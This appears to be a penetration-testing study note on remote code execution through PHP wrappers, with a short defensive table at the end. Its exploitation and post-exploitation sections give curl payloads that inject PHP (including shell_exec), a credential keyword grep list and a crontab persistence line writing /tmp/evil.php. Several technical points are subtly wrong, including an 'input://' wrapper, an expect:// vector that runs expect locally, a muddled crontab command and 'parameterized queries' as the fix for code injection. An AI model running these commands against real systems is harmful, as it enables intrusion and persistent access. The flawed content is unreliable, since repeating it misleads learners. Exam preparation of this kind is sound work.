```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-wrappers-rce
date: "2023-11-08"
status: complete
difficulty: intermediate
---

# PHP Wrappers RCE

> **🎯 Objective:** Understand and exploit Remote Code Execution (RCE) vulnerabilities using PHP wrappers.

---

## 📋 Overview

PHP wrappers are special URLs that allow data to be read or written directly from/to a stream. They can be exploited for remote code execution if not properly sanitized by the application.

**Key Concepts:**
- Data://
- Input://
- Expect://
- Base64 Encoding

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-php-version <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -I http://<TARGET_IP>/path/to/vulnerable/script.php
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| PHP Wrappers RCE via data:// | Allows arbitrary code execution | Critical |
| PHP Wrappers RCE via php://input + POST | Allows arbitrary code execution | High |
| PHP Wrappers RCE via expect:// | Allows shell command execution | Medium |

### Misconfiguration Checklist
- [ ] Unsanitized user input in PHP scripts
- [ ] Lack of proper validation for data://, input://, and expect:// URLs

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Data://
```bash
curl -X POST http://<TARGET_IP>/path/to/vulnerable/script.php --data-urlencode 'data=data://text/plain;base64,BASE64_ENCODED_PAYLOAD'
```

### Attack Vector 2: php://input + POST
```bash
curl -X POST http://<TARGET_IP>/path/to/vulnerable/script.php --data "php=<?php echo shell_exec('whoami'); ?>"
```

### Attack Vector 3: expect://
```bash
expect -c 'spawn /bin/bash; send "id\r"; interact'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
curl -X POST http://<TARGET_IP>/path/to/vulnerable/script.php --data-urlencode 'data=data://text/plain;base64,BASE64_ENCODED_PRIVILEGE_ESCALATION_PAYLOAD'
```

### Persistence & Lateral Movement
```bash
echo "*/5 * * * * /usr/bin/php -r '$(base64 -d <<< BASE64_ENCODED_PHP_SHELLCODE)' > /tmp/evil.php 2>&1" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
PHP Wrappers RCE
├── Data://
│   ├── Base64 Encoding
│   └── Arbitrary Code Execution
├── Input:// + POST
│   ├── Unsanitized User Input
│   └── Arbitrary Code Execution
└── Expect://
    ├── Shell Command Execution
    └── Privilege Escalation
```

> [!SUCCESS] PHP Wrappers RCE Rule of Thumb
> Always look for unsanitized user input and validate all data://, php://input, and expect:// URLs.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Data:// RCE | Monitor for base64 encoded payloads in HTTP requests | Sanitize and validate all inputs |
| Input:// + POST RCE | Look for PHP code injection attempts | Use parameterized queries and input validation |
| Expect:// Shell Execution | Detect unusual shell command execution patterns | Restrict use of expect and similar utilities |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PHP wrappers can be exploited via data://, php://input + POST, and expect://.
> 2. Base64 encoding is often used to obfuscate payloads in RCE attacks.
> 3. Proper validation and sanitization of user inputs are crucial.

---

## 🔗 Related Topics

- [[PHP Injection]]
- [[Remote Code Execution (RCE)]]
- [[Input Validation]]

---

## 🧪 Practice

- [ ] HTB Room: PHP Wrappers
- [ ] CTF Challenge: Data URL RCE
- [ ] Reproduce exploit manually without tools
```